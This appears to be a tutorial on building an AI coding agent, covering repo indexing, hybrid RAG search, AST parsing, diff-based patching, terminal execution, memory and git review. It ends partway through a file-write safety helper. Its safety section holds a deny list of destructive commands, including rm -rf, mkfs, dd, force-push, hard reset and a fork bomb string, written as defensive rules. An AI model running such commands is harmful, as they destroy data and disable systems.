
## Important features

The first eight components form the **core edit loop**. Components 9–12 are
production additions covered later in this doc.

|  # | Feature                  | Purpose                                              |
|----|--------------------------|------------------------------------------------------|
|  1 | Code indexing            | Understand the full repo                             |
|  2 | RAG search               | Find related files                                   |
|  3 | AST parsing              | Understand functions / classes                       |
|  4 | Patch editing            | Safe file changes                                    |
|  5 | Terminal execution       | Run tests and commands                               |
|  6 | Memory / context         | Remember previous steps                              |
|  7 | Git diff review          | Show what changed                                    |
|  8 | Safety limits            | Avoid deleting files accidentally                    |
|  9 | Tool / function calling  | Let the LLM actually drive sections 1–8              |
| 10 | Context budgeting        | Fit prompt + chunks + memory inside the model window |
| 11 | Sandboxed execution      | Contain the blast radius of section 5                |
| 12 | Secret redaction         | Don't leak `.env`, keys, tokens to the LLM           |

## Recommended stack

- **Backend:** Python or Node.js
- **LLM:** OpenAI / Anthropic / local model
- **Search:** ripgrep + embeddings
- **Vector DB:** Chroma / FAISS / Qdrant
- **Editor:** VS Code extension first
- **Code editing:** unified diff patches
- **Terminal:** subprocess

## Build order

1. Build CLI agent
2. Add file search
3. Add read / write / edit tools
4. Add terminal command tool
5. Add test-fix loop
6. Add repo indexing
7. Convert it into a VS Code extension

---

The first two components are:

```text
1. Code indexing → collect and store repo information
2. RAG search    → retrieve the most relevant files/chunks for the user query
```

## 1. Code indexing

Code indexing means scanning your repo and creating searchable chunks from the code.

Basic steps:

```text
Repo folder
  ↓
Walk files
  ↓
Ignore unwanted files (.gitignore, binaries, big files)
  ↓
Split code into chunks (with line numbers)
  ↓
Embed chunks → vectors
  ↓
Store chunks + vectors + metadata (vector DB)
  ↓
Save file hashes for incremental re-index
```

### 1.1 Decide what to index

Filter by directory, extension, file size, and binary check.

```python
from pathlib import Path

IGNORE_DIRS = {
    ".git", "node_modules", "__pycache__", ".venv", "venv",
    "dist", "build", ".next", ".cache", "target", ".idea", ".vscode",
}
CODE_EXTENSIONS = {
    ".py", ".js", ".ts", ".tsx", ".jsx",
    ".java", ".go", ".rs", ".rb", ".php",
    ".c", ".cpp", ".h", ".hpp", ".cs",
    ".md", ".json", ".yaml", ".yml", ".toml",
}
MAX_FILE_BYTES = 1_000_000  # skip files > 1 MB

def is_binary(path: Path, sample: int = 2048) -> bool:
    try:
        with path.open("rb") as f:
            return b"\x00" in f.read(sample)
    except OSError:
        return True

def should_index(path: Path) -> bool:
    if any(part in IGNORE_DIRS for part in path.parts):
        return False
    if path.suffix not in CODE_EXTENSIONS:
        return False
    try:
        if path.stat().st_size > MAX_FILE_BYTES:
            return False
    except OSError:
        return False
    return not is_binary(path)
```

> Tip: also honor `.gitignore` via `pathspec` or by running
> `git ls-files` to get only tracked files.

### 1.2 Read files safely

```python
def read_repo(repo_path: str):
    files = []
    for path in Path(repo_path).rglob("*"):
        if not path.is_file() or not should_index(path):
            continue
        try:
            content = path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        files.append({
            "path": str(path.relative_to(repo_path)),
            "content": content,
        })
    return files
```

### 1.3 Chunk with line numbers

Char-based chunking can split lines in half. Better: chunk by lines so
every chunk has a clean `start_line` / `end_line` (needed later for
jump-to-code and patching).

```python
def chunk_lines(text: str, max_lines: int = 60, overlap: int = 10):
    lines = text.splitlines()
    chunks = []
    start = 0
    while start < len(lines):
        end = min(start + max_lines, len(lines))
        chunk = "\n".join(lines[start:end])
        chunks.append({
            "start_line": start + 1,   # 1-based
            "end_line": end,
            "content": chunk,
        })
        if end == len(lines):
            break
        start = end - overlap
    return chunks
```

> For long files, prefer **symbol-aware chunks** (one chunk per
> function/class) using AST (see section 3). Fall back to line chunks
> for non-code files (Markdown, JSON, etc.).

### 1.4 Embed chunks

Turn each chunk into a vector so RAG search can compare by meaning,
not just keywords.

```python
# pseudo-code; swap in OpenAI, sentence-transformers, Ollama, etc.
def embed(texts: list[str]) -> list[list[float]]:
    # return [model.encode(t) for t in texts]
    ...
```

### 1.5 Build the index

Each record carries enough metadata to (a) rank results, (b) show the
user where it came from, and (c) feed line ranges back to the patcher.

```python
import hashlib

def file_hash(content: str) -> str:
    return hashlib.sha1(content.encode("utf-8")).hexdigest()

def build_index(repo_path: str):
    files = read_repo(repo_path)
    records = []

    for file in files:
        fhash = file_hash(file["content"])
        chunks = chunk_lines(file["content"])
        texts = [c["content"] for c in chunks]
        vectors = embed(texts)

        for i, (chunk, vector) in enumerate(zip(chunks, vectors)):
            records.append({
                "id": f"{file['path']}::chunk_{i}",
                "path": file["path"],
                "chunk_id": i,
                "start_line": chunk["start_line"],
                "end_line": chunk["end_line"],
                "content": chunk["content"],
                "vector": vector,
                "file_hash": fhash,
                "lang": Path(file["path"]).suffix.lstrip("."),
            })
    return records
```

### 1.6 Persist + incremental re-index

Don't rebuild the whole index on every change. Track file hashes and
only re-embed files whose hash changed.

```python
import json
from pathlib import Path

INDEX_DIR = Path(".agent")

def save_index(records, path: Path = INDEX_DIR / "index.json"):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(records), encoding="utf-8")

def load_index(path: Path = INDEX_DIR / "index.json"):
    if not path.exists():
        return []
    return json.loads(path.read_text(encoding="utf-8"))

def reindex_changed(repo_path: str):
    old = load_index()
    old_hashes = {r["path"]: r["file_hash"] for r in old}

    files = read_repo(repo_path)
    keep = [r for r in old if r["path"] in {f["path"] for f in files}]

    changed = [
        f for f in files
        if old_hashes.get(f["path"]) != file_hash(f["content"])
    ]

    # rebuild only changed files
    new_records = []
    for file in changed:
        # ... same chunk + embed loop as build_index ...
        pass

    keep = [r for r in keep if r["path"] not in {f["path"] for f in changed}]
    save_index(keep + new_records)
```

> In production, store vectors in a real vector DB
> (Chroma / FAISS / Qdrant) instead of JSON, and persist
> `file_hash` + `mtime` in a sidecar table for fast diffs.

### Output record shape

```python
{
    "id": "src/image_search.py::chunk_2",
    "path": "src/image_search.py",
    "chunk_id": 2,
    "start_line": 41,
    "end_line": 92,
    "content": "def search_for_images(...):\n    ...",
    "vector": [0.012, -0.034, ...],
    "file_hash": "9f1c...",
    "lang": "py",
}
```

This is enough for RAG search (section 2), AST lookups (section 3),
and patch targeting (section 4).

---

## 2. RAG search

RAG (Retrieval-Augmented Generation) search means: given a user
query, find the most relevant chunks from the index (section 1) and
hand them to the LLM as context — so the model "knows" the repo
without you sending the whole codebase.

```text
User query
  ↓
(optional) keyword pre-filter (ripgrep / BM25)
  ↓
Embed query → vector
  ↓
Vector similarity search over index
  ↓
Hybrid score = keyword + vector
  ↓
Re-rank top-k (optional)
  ↓
Deduplicate + group by file
  ↓
Build LLM context (chunks + path + line range)
```

### 2.1 Keyword pre-filter (optional but cheap)

Pure vector search misses exact symbol names. A fast keyword pass
(ripgrep or BM25) catches things like function names and error
strings.

```python
import subprocess

def ripgrep(query: str, repo_path: str, max_hits: int = 50):
    out = subprocess.run(
        ["rg", "--json", "-n", "-S", query, repo_path],
        capture_output=True, text=True,
    ).stdout
    hits = []
    for line in out.splitlines():
        # parse rg --json: {"type":"match","data":{"path":..., "line_number":..., "lines":...}}
        # (omitted for brevity — use json.loads)
        ...
    return hits[:max_hits]
```

### 2.2 Embed the query and search

```python
import math

def cosine(a, b):
    dot = sum(x * y for x, y in zip(a, b))
    na = math.sqrt(sum(x * x for x in a))
    nb = math.sqrt(sum(y * y for y in b))
    return dot / (na * nb + 1e-9)

def vector_search(query: str, index, k: int = 20):
    qvec = embed([query])[0]
    scored = [(cosine(qvec, r["vector"]), r) for r in index]
    scored.sort(key=lambda x: x[0], reverse=True)
    return scored[:k]
```

> In production, replace the linear scan with a real vector DB
> (Chroma / FAISS / Qdrant) — same idea, just faster and persistent.

### 2.3 Hybrid scoring (keyword + vector)

Combine both signals. Boost a chunk if the query terms appear
literally inside it.

```python
def keyword_score(query: str, text: str) -> float:
    terms = [t.lower() for t in query.split() if len(t) > 2]
    if not terms:
        return 0.0
    text_l = text.lower()
    hits = sum(text_l.count(t) for t in terms)
    return hits / (len(terms) + 1)

def hybrid_search(query: str, index, k: int = 8, alpha: float = 0.7):
    # alpha = weight on vector score; (1-alpha) on keyword score
    qvec = embed([query])[0]
    scored = []
    for r in index:
        v = cosine(qvec, r["vector"])
        kscore = keyword_score(query, r["content"])
        scored.append((alpha * v + (1 - alpha) * kscore, r))
    scored.sort(key=lambda x: x[0], reverse=True)
    return scored[:k]
```

### 2.4 Deduplicate and group by file

If three chunks come from the same file, give the LLM one merged
window instead of three near-duplicates. Saves tokens and gives
better context.

```python
def group_by_file(results, max_per_file: int = 2):
    seen = {}
    out = []
    for score, r in results:
        seen.setdefault(r["path"], 0)
        if seen[r["path"]] >= max_per_file:
            continue
        seen[r["path"]] += 1
        out.append((score, r))
    return out
```

### 2.5 Build the LLM context block

Include `path` and line range so the LLM (and the patcher in
section 4) can target edits precisely.

```python
def format_context(results) -> str:
    parts = []
    for score, r in results:
        header = f"# {r['path']}:{r['start_line']}-{r['end_line']}  (score={score:.2f})"
        parts.append(f"{header}\n```{r.get('lang','')}\n{r['content']}\n```")
    return "\n\n".join(parts)
```

### 2.6 Full retrieve function

```python
def rag_search(query: str, index, k: int = 8):
    raw = hybrid_search(query, index, k=k * 3)   # over-fetch
    grouped = group_by_file(raw, max_per_file=2)
    top = grouped[:k]
    return {
        "results": [r for _, r in top],
        "context": format_context(top),
    }
```

Usage:

```python
index = load_index()                              # from section 1
hits = rag_search("where is search_for_images defined?", index, k=6)

print(hits["context"])
# # src/image_search.py:41-92  (score=0.87)
# ```py
# def search_for_images(history, user_query, top_k=5):
#     ...
# ```
```

### 2.7 Query expansion (optional)

For vague user prompts ("fix the image bug"), ask the LLM to rewrite
the query into 2–3 search-friendly variants and merge results.

```python
def expand_query(user_query: str) -> list[str]:
    # llm("Rewrite this as 3 short search queries: " + user_query)
    return [user_query, ...]

def multi_query_search(user_query: str, index, k: int = 8):
    queries = expand_query(user_query)
    pool = {}
    for q in queries:
        for score, r in hybrid_search(q, index, k=k):
            prev = pool.get(r["id"], (0, r))[0]
            if score > prev:
                pool[r["id"]] = (score, r)
    ranked = sorted(pool.values(), key=lambda x: x[0], reverse=True)
    return ranked[:k]
```

### 2.8 Things that bite you in practice

```text
- Pure cosine misses exact symbol names → use hybrid scoring
- Same file dominates results          → cap chunks per file
- Stale index after edits              → call reindex_changed() first
- Too-long chunks blow the context     → cap total chars sent to LLM
- Markdown / config files outrank code → weight by file type if needed
- Query is too vague                   → expand into multiple queries
```

### Output shape (consumed by section 3 + 4)

```python
{
    "results": [
        {
            "path": "src/image_search.py",
            "start_line": 41,
            "end_line": 92,
            "content": "...",
            "score": 0.87,
        },
        ...
    ],
    "context": "# src/image_search.py:41-92 ...\n```py\n...\n```",
}
```



## 3. AST parsing → read code structure: functions, classes, imports

AST (Abstract Syntax Tree) parsing turns source code into a tree your
agent can query. Unlike regex or text search, an AST gives you exact
**names, line ranges, arguments, decorators, base classes, and call
sites** — the precise targets a patcher (section 4) needs.

```text
File path
  ↓
Read source
  ↓
Parse → AST
  ↓
Walk nodes (imports / classes / functions / calls)
  ↓
Emit symbol table (name, line span, args, parents)
  ↓
Index / store for fast lookup
```

### 3.1 Why an AST (not regex)

```text
- "def foo" inside a string/comment        → regex false-positive
- Multi-line decorators / type hints        → regex breaks
- Nested classes & methods                  → regex can't track scope
- "where is X called?"                      → needs call-graph (AST)
- "what does this function return?"         → needs node types
```

### 3.2 Parse a Python file

Captures imports, classes (with methods + bases + decorators),
functions (with args + decorators + line span).

```python
import ast
from pathlib import Path

def _end_line(node) -> int:
    return getattr(node, "end_lineno", node.lineno)

def _decorators(node) -> list[str]:
    out = []
    for d in getattr(node, "decorator_list", []):
        out.append(ast.unparse(d) if hasattr(ast, "unparse") else "")
    return out

def parse_python_file(file_path: str) -> dict:
    source = Path(file_path).read_text(encoding="utf-8", errors="ignore")
    try:
        tree = ast.parse(source)
    except SyntaxError as e:
        return {"file": file_path, "error": str(e)}

    result = {
        "file": file_path,
        "imports": [],
        "classes": [],
        "functions": [],
    }

    # top-level only for functions/classes (so methods aren't double-counted)
    for node in tree.body:
        if isinstance(node, ast.Import):
            for alias in node.names:
                result["imports"].append(alias.name)

        elif isinstance(node, ast.ImportFrom):
            module = node.module or ""
            for alias in node.names:
                result["imports"].append(f"{module}.{alias.name}")

        elif isinstance(node, ast.ClassDef):
            methods = []
            for item in node.body:
                if isinstance(item, (ast.FunctionDef, ast.AsyncFunctionDef)):
                    methods.append({
                        "name": item.name,
                        "start_line": item.lineno,
                        "end_line": _end_line(item),
                        "args": [a.arg for a in item.args.args],
                        "decorators": _decorators(item),
                        "is_async": isinstance(item, ast.AsyncFunctionDef),
                    })
            result["classes"].append({
                "name": node.name,
                "start_line": node.lineno,
                "end_line": _end_line(node),
                "bases": [ast.unparse(b) for b in node.bases] if hasattr(ast, "unparse") else [],
                "decorators": _decorators(node),
                "methods": methods,
            })

        elif isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            result["functions"].append({
                "name": node.name,
                "start_line": node.lineno,
                "end_line": _end_line(node),
                "args": [a.arg for a in node.args.args],
                "decorators": _decorators(node),
                "is_async": isinstance(node, ast.AsyncFunctionDef),
            })

    return result
```

### 3.3 Find call sites (mini call-graph)

Useful for "what calls `search_for_images`?" — answer impact-of-change
questions before patching.

```python
def find_calls(file_path: str, func_name: str) -> list[dict]:
    source = Path(file_path).read_text(encoding="utf-8", errors="ignore")
    tree = ast.parse(source)
    hits = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            name = None
            if isinstance(node.func, ast.Name):
                name = node.func.id
            elif isinstance(node.func, ast.Attribute):
                name = node.func.attr
            if name == func_name:
                hits.append({
                    "file": file_path,
                    "line": node.lineno,
                    "code": ast.unparse(node) if hasattr(ast, "unparse") else "",
                })
    return hits
```

### 3.4 Extract a single symbol's source

Once a patch needs to change `search_for_images`, slice it out of the
file using the line span returned above. This is what gets sent to
the LLM.

```python
def get_symbol_source(file_path: str, name: str) -> dict | None:
    info = parse_python_file(file_path)
    for sym in info.get("functions", []) + [
        m for c in info.get("classes", []) for m in c["methods"]
    ]:
        if sym["name"] == name:
            lines = Path(file_path).read_text(encoding="utf-8").splitlines()
            return {
                "file": file_path,
                "name": name,
                "start_line": sym["start_line"],
                "end_line": sym["end_line"],
                "source": "\n".join(lines[sym["start_line"] - 1: sym["end_line"]]),
            }
    return None
```

### 3.5 Build a repo-wide symbol index

Lets the agent answer "where is X defined?" in O(1).

```python
def build_symbol_index(repo_path: str) -> dict:
    symbols = {}   # name -> list of {file, kind, start_line, end_line}
    for path in Path(repo_path).rglob("*.py"):
        if any(p in path.parts for p in (".git", ".venv", "node_modules")):
            continue
        info = parse_python_file(str(path))
        for f in info.get("functions", []):
            symbols.setdefault(f["name"], []).append({
                "file": str(path.relative_to(repo_path)),
                "kind": "function",
                "start_line": f["start_line"],
                "end_line": f["end_line"],
            })
        for c in info.get("classes", []):
            symbols.setdefault(c["name"], []).append({
                "file": str(path.relative_to(repo_path)),
                "kind": "class",
                "start_line": c["start_line"],
                "end_line": c["end_line"],
            })
            for m in c["methods"]:
                key = f"{c['name']}.{m['name']}"
                symbols.setdefault(key, []).append({
                    "file": str(path.relative_to(repo_path)),
                    "kind": "method",
                    "start_line": m["start_line"],
                    "end_line": m["end_line"],
                })
    return symbols
```

### 3.6 Other languages (tree-sitter)

Python's `ast` only handles Python. For JS/TS/Go/Rust/Java, use
[tree-sitter](https://tree-sitter.github.io/) — same API shape, one
parser per language.

```python
# pseudo-code
# from tree_sitter_languages import get_parser
# parser = get_parser("typescript")
# tree = parser.parse(source.encode())
# walk tree.root_node, look for "function_declaration", "class_declaration", etc.
```

### 3.7 Example

```python
# sample.py
import os

class ImageExtractor:
    @staticmethod
    def extract_pdf_images(file_path):
        pass

async def search_for_images(history, user_query, top_k=5):
    pass
```

```python
info = parse_python_file("sample.py")
```

Output:

```python
{
    "file": "sample.py",
    "imports": ["os"],
    "classes": [
        {
            "name": "ImageExtractor",
            "start_line": 4,
            "end_line": 7,
            "bases": [],
            "decorators": [],
            "methods": [
                {
                    "name": "extract_pdf_images",
                    "start_line": 6,
                    "end_line": 7,
                    "args": ["file_path"],
                    "decorators": ["staticmethod"],
                    "is_async": False,
                }
            ],
        }
    ],
    "functions": [
        {
            "name": "search_for_images",
            "start_line": 9,
            "end_line": 10,
            "args": ["history", "user_query", "top_k"],
            "decorators": [],
            "is_async": True,
        }
    ],
}
```

### 3.8 Questions the agent can now answer

```text
- Where is `search_for_images` defined?         → symbol index
- Which class contains `extract_pdf_images`?    → parse_python_file
- What are the args of `search_for_images`?     → functions[].args
- Who calls `search_for_images`?                → find_calls
- Give me only the source of that one function  → get_symbol_source
- Is it async? decorated? a method?             → flags on the node
```

### 3.9 Pitfalls

```text
- ast.walk() vs tree.body          → walk descends into methods,
                                     causing duplicates. Iterate
                                     tree.body for top-level only.
- end_lineno missing on Python <3.8 → fallback to lineno
- Dynamic code (eval/exec)         → AST won't see it
- Macros / decorators that rewrite → AST shows source, not runtime
- Non-Python files                 → use tree-sitter
- SyntaxError                       → catch and return error record,
                                     don't crash the indexer
```

### Output shape (consumed by section 4)

```python
{
    "file": "src/image_search.py",
    "imports": ["os", "vector.search"],
    "classes": [{ "name": ..., "start_line": ..., "end_line": ..., "methods": [...] }],
    "functions": [{ "name": ..., "start_line": ..., "end_line": ..., "args": [...] }],
}
```

The `start_line` / `end_line` here are exactly what the patcher uses
to scope a unified diff to a single function.


## 4. Patch editing → safely edit files using diffs instead of rewriting whole files

Patch editing means your agent produces a small **unified diff** and
applies it to the working tree — instead of rewriting whole files.
This keeps edits minimal, reviewable, and easy to revert.

```text
LLM gets file + line range (sections 1-3)
  ↓
LLM produces unified diff
  ↓
Validate diff (parse, line targets exist)
  ↓
Dry-run apply (`git apply --check`)
  ↓
Apply (`git apply`) OR fall back to search/replace
  ↓
Run tests (section 5)
  ↓
FAIL → send stderr back to LLM, retry
PASS → diff review (section 7) → commit
```

### 4.1 Why a diff (not a full file rewrite)

```text
- Smaller payload   → cheaper LLM calls, fewer hallucinated rewrites
- Targeted change   → other functions in the file are untouched
- Easy to revert    → `git checkout -- file` or reverse the patch
- Reviewable        → humans (and the LLM) can audit a few lines
- Composable        → multiple files in one patch
```

### 4.2 Diff format the LLM should produce

Standard unified diff with `diff --git` headers and proper hunk
ranges. Example:

```diff
diff --git a/src/image_search.py b/src/image_search.py
--- a/src/image_search.py
+++ b/src/image_search.py
@@ -38,7 +38,10 @@
     # build a query vector and look up nearest chunks
     # see vector_search() in section 2
 
-def search_for_images(history, user_query, top_k=5):
-    results = vector_search(user_query, limit=top_k)
+def search_for_images(history, user_query, top_k=None):
+    if top_k is None:
+        results = vector_search(user_query)
+    else:
+        results = vector_search(user_query, limit=top_k)
     return results
     # caller formats the results for the LLM
     # see format_context() in section 2
```

Key rules to put in the system prompt:

```text
- Use `diff --git a/<path> b/<path>` headers (paths relative to repo root).
- Include real line numbers in the @@ hunk header.
- Provide >= 3 lines of unchanged context above and below changes.
- Never invent paths. Only patch files that were retrieved.
- One file per `diff --git` block. Multiple blocks per patch are allowed.
- Trailing newline at end of patch.
```

### 4.3 Validate before applying

Don't run `git apply` on raw LLM output. Validate first.

```python
import re
from pathlib import Path

DIFF_HEADER = re.compile(r"^diff --git a/(.+?) b/(.+?)$", re.M)

def parse_touched_paths(patch_text: str) -> list[str]:
    return list({m.group(2) for m in DIFF_HEADER.finditer(patch_text)})

def validate_patch(patch_text: str, repo_path: str) -> tuple[bool, str]:
    paths = parse_touched_paths(patch_text)
    if not paths:
        return False, "no `diff --git` headers found"

    for p in paths:
        # safety: must stay inside repo (see section 8)
        target = (Path(repo_path) / p).resolve()
        if not str(target).startswith(str(Path(repo_path).resolve())):
            return False, f"path escapes repo: {p}"

    if not patch_text.endswith("\n"):
        return False, "patch must end with newline"

    return True, "ok"
```

### 4.4 Apply with `git apply` (with dry-run)

```python
import subprocess
import tempfile
from pathlib import Path

def apply_patch(patch_text: str, repo_path: str) -> dict:
    ok, reason = validate_patch(patch_text, repo_path)
    if not ok:
        return {"success": False, "error": f"invalid patch: {reason}"}

    with tempfile.NamedTemporaryFile(
        "w", suffix=".patch", delete=False, encoding="utf-8"
    ) as f:
        f.write(patch_text)
        patch_file = f.name

    # 1. dry-run
    check = subprocess.run(
        ["git", "apply", "--check", patch_file],
        cwd=repo_path, capture_output=True, text=True,
    )
    if check.returncode != 0:
        return {
            "success": False,
            "stage": "check",
            "error": check.stderr.strip(),
            "patch_file": patch_file,
        }

    # 2. real apply (allow small fuzz: --recount, --whitespace=fix)
    apply = subprocess.run(
        ["git", "apply", "--recount", "--whitespace=fix", patch_file],
        cwd=repo_path, capture_output=True, text=True,
    )
    if apply.returncode != 0:
        return {
            "success": False,
            "stage": "apply",
            "error": apply.stderr.strip(),
            "patch_file": patch_file,
        }

    return {
        "success": True,
        "touched": parse_touched_paths(patch_text),
        "patch_file": patch_file,
    }
```

> Useful flags:
> - `--check` → dry-run, no changes
> - `--3way` → fall back to a 3-way merge if context drifted
> - `--reject` → write `.rej` files for failed hunks instead of all-or-nothing
> - `--recount` → tolerate slightly off `@@` line counts

### 4.5 Search/replace fallback

Unified diffs are brittle when line numbers drift (someone edited the
file while the LLM was thinking). Many production agents use a
**search/replace block** as the LLM-friendly format and convert it
into an edit.

LLM emits:

```text
*** Edit: src/image_search.py
<<<<<<< SEARCH
def search_for_images(history, user_query, top_k=5):
    results = vector_search(user_query, limit=top_k)
    return results
=======
def search_for_images(history, user_query, top_k=None):
    if top_k is None:
        results = vector_search(user_query)
    else:
        results = vector_search(user_query, limit=top_k)
    return results
>>>>>>> REPLACE
```

Applier:

```python
def apply_search_replace(path: str, search: str, replace: str) -> dict:
    p = Path(path)
    src = p.read_text(encoding="utf-8")
    count = src.count(search)
    if count == 0:
        return {"success": False, "error": "SEARCH block not found"}
    if count > 1:
        return {"success": False, "error": f"SEARCH block matches {count} places; add more context"}
    new_src = src.replace(search, replace, 1)
    atomic_write(p, new_src)
    return {"success": True}
```

This sidesteps line-number drift entirely. Use diff for big multi-file
refactors, search/replace for surgical edits.

### 4.6 Atomic file write

Never overwrite a file in place — write to a temp file in the same
directory, then `os.replace` so a crash mid-write can't corrupt code.

```python
import os
import tempfile
from pathlib import Path

def atomic_write(path: Path, content: str):
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    fd, tmp = tempfile.mkstemp(dir=str(path.parent), prefix=".tmp-", suffix=path.suffix)
    try:
        with os.fdopen(fd, "w", encoding="utf-8", newline="") as f:
            f.write(content)
        os.replace(tmp, path)   # atomic on POSIX & NTFS
    except Exception:
        try: os.unlink(tmp)
        except OSError: pass
        raise
```

### 4.7 Test-fix retry loop

```python
def edit_with_retry(
    user_task: str,
    repo_path: str,
    propose_patch,                  # callable: (task, last_error) -> patch_text
    test_cmd: list[str] = ["pytest", "-q"],
    max_retries: int = 3,
) -> dict:
    last_error = None
    for attempt in range(max_retries):
        patch = propose_patch(user_task, last_error)
        result = apply_patch(patch, repo_path)
        if not result["success"]:
            last_error = f"patch failed: {result['error']}"
            continue

        run = subprocess.run(test_cmd, cwd=repo_path, capture_output=True, text=True)
        if run.returncode == 0:
            return {"success": True, "attempts": attempt + 1}

        # tests failed → revert and retry with feedback
        last_error = run.stdout[-2000:] + "\n" + run.stderr[-2000:]
        subprocess.run(["git", "checkout", "--", "."], cwd=repo_path)

    return {"success": False, "error": last_error}
```

### 4.8 End-to-end safer patch workflow

```text
1. Search relevant file              (section 2)
2. Read file                         (section 1)
3. Use AST to locate symbol + lines  (section 3)
4. Ask LLM for a unified diff OR search/replace block
5. Validate diff (paths, headers, newline)
6. Safety check (path inside repo)   (section 8)
7. Dry-run with `git apply --check`
8. Apply (or fall back to --3way / search-replace)
9. Run tests / lint                  (section 5)
10. On failure → revert, send stderr to LLM, retry (max N)
11. On success → show diff           (section 7)
12. Approve → commit; reject → revert
```

### 4.9 Pitfalls

```text
- LLM invents file paths             → only allow paths from RAG hits
- Line numbers drift                 → use --3way or search/replace
- CRLF vs LF endings                 → keep `newline=""` on write; configure
                                       core.autocrlf for cross-platform repos
- Tabs vs spaces in context lines    → preserve verbatim, don't normalize
- Patch missing trailing newline     → reject in validate_patch
- Multi-file patch partially fails   → use --reject to keep good hunks,
                                       or revert all and retry
- Binary files                       → don't patch; rewrite with atomic_write
- Symlinks pointing outside repo     → resolve() before safety check
```

### Output shape (consumed by sections 5 and 7)

```python
{
    "success": True,
    "touched": ["src/image_search.py"],
    "patch_file": "/tmp/agent.xxxxx.patch",   # for audit / rollback
}
```


## 5. Terminal execution → run tests and commands

Terminal execution lets your agent run shell commands (tests, linters, build steps) and feed the output back to the LLM.

```text
LLM decides command
  ↓
Run in subprocess
  ↓
Capture stdout + stderr + exit code
  ↓
Send result back to LLM
```

Simple runner:

```python
import subprocess

def run_command(cmd: list[str], cwd: str, timeout: int = 60):
    try:
        result = subprocess.run(
            cmd,
            cwd=cwd,
            capture_output=True,
            text=True,
            timeout=timeout,
        )
        return {
            "success": result.returncode == 0,
            "exit_code": result.returncode,
            "stdout": result.stdout,
            "stderr": result.stderr,
        }
    except subprocess.TimeoutExpired:
        return {
            "success": False,
            "exit_code": -1,
            "stdout": "",
            "stderr": f"Command timed out after {timeout}s",
            "error": f"Command timed out after {timeout}s",
        }
```

Usage:

```python
result = run_command(["pytest", "-q"], cwd="/path/to/repo")
print(result["stdout"])
```

Test-fix loop pattern:

```text
1. Apply patch
2. Run tests
3. If failed → send stderr back to LLM
4. LLM generates new patch
5. Repeat (max N retries)
```

---

## 6. Memory/context → remember previous steps

Memory lets your agent recall earlier actions, files it read, and decisions it made — so it doesn't repeat work or lose track.

Two layers of memory:

```text
Short-term  →  current conversation (messages, tool calls)
Long-term   →  facts saved across sessions (preferences, repo notes)
```

Simple in-memory store:

```python
class AgentMemory:
    def __init__(self):
        self.messages = []      # conversation history
        self.files_read = {}    # path -> content snapshot
        self.actions = []       # tool calls + results

    def add_message(self, role: str, content: str):
        self.messages.append({"role": role, "content": content})

    def remember_file(self, path: str, content: str):
        self.files_read[path] = content

    def log_action(self, tool: str, args: dict, result: dict):
        self.actions.append({
            "tool": tool,
            "args": args,
            "result": result,
        })

    def recent_context(self, n: int = 10):
        return self.messages[-n:]
```

Persist long-term notes to disk:

```python
import json
from pathlib import Path

def save_notes(notes: dict, path: str = ".agent/memory.json"):
    Path(path).parent.mkdir(parents=True, exist_ok=True)
    Path(path).write_text(json.dumps(notes, indent=2), encoding="utf-8")

def load_notes(path: str = ".agent/memory.json") -> dict:
    file = Path(path)
    if not file.exists():
        return {}
    return json.loads(file.read_text(encoding="utf-8"))
```

This helps your agent answer:

- "What file did we edit last?"
- "Which tests already passed?"
- "What did the user ask earlier?"

---

## 7. Git diff review → show what changed

Before committing or applying changes, your agent should show a diff so the user (or the LLM itself) can review.

```text
Make changes
  ↓
Run git diff
  ↓
Show diff to user / LLM
  ↓
Approve → commit
Reject  → revert
```

Diff helper:

```python
import subprocess

def get_diff(repo_path: str, staged: bool = False) -> str:
    cmd = ["git", "diff"]
    if staged:
        cmd.append("--cached")

    result = subprocess.run(
        cmd,
        cwd=repo_path,
        capture_output=True,
        text=True,
    )
    return result.stdout

def get_changed_files(repo_path: str) -> list[str]:
    result = subprocess.run(
        ["git", "status", "--porcelain"],
        cwd=repo_path,
        capture_output=True,
        text=True,
    )
    files = []
    for line in result.stdout.splitlines():
        # porcelain format: "XY<space>path" (XY = 2 status chars).
        # For renames the path is "old -> new"; keep only the new path.
        path = line[3:].strip()
        if " -> " in path:
            path = path.split(" -> ", 1)[1]
        files.append(path)
    return files
```

Usage:

```python
diff = get_diff("/path/to/repo")
print(diff)

# Example output:
# diff --git a/image_search.py b/image_search.py
# --- a/image_search.py
# +++ b/image_search.py
# @@ -1,3 +1,3 @@
# -def search_for_images(history, user_query, top_k=5):
# +def search_for_images(history, user_query, top_k=None):
```

Revert if rejected:

```python
def revert_changes(repo_path: str):
    subprocess.run(["git", "checkout", "--", "."], cwd=repo_path)
```

---

## 8. Safety limits → avoid deleting files accidentally

Safety limits prevent your agent from running destructive commands without confirmation.

Things to guard against:

```text
- rm -rf, deleting files outside the repo
- git push --force, git reset --hard
- Writing to system paths (/etc, /usr, ~/.ssh)
- Running unknown shell commands
- Editing files outside the workspace
```

Path safety check:

```python
from pathlib import Path

def is_safe_path(target: str, repo_root: str) -> bool:
    repo = Path(repo_root).resolve()
    path = Path(target).resolve()
    try:
        path.relative_to(repo)
        return True
    except ValueError:
        return False  # path is outside repo
```

Command allowlist / denylist:

```python
DENY_COMMANDS = {"rm", "mkfs", "dd", "shutdown", "reboot"}
DENY_PATTERNS = ["rm -rf", "git push --force", "git reset --hard", ":(){:|:&};:"]

def is_safe_command(cmd: list[str]) -> tuple[bool, str]:
    if not cmd:
        return False, "Empty command"

    if cmd[0] in DENY_COMMANDS:
        return False, f"Command '{cmd[0]}' is blocked"

    full = " ".join(cmd)
    for bad in DENY_PATTERNS:
        if bad in full:
            return False, f"Pattern '{bad}' is blocked"

    return True, "ok"
```

Confirmation wrapper for risky actions:

```python
def confirm_and_run(cmd: list[str], repo_path: str, auto_approve: bool = False):
    ok, reason = is_safe_command(cmd)
    if not ok:
        return {"success": False, "error": reason}

    if not auto_approve:
        answer = input(f"Run `{' '.join(cmd)}`? [y/N] ")
        if answer.lower() != "y":
            return {"success": False, "error": "User rejected"}

    return run_command(cmd, cwd=repo_path)
```

Safer file write:

```python
def safe_write(path: str, content: str, repo_root: str):
    if not is_safe_path(path, repo_root):
        raise PermissionError(f"Refusing to write outside repo: {path}")

    # backup before overwrite (use bytes so binary files survive intact)
    target = Path(path)
    if target.exists():
        backup = target.with_suffix(target.suffix + ".bak")
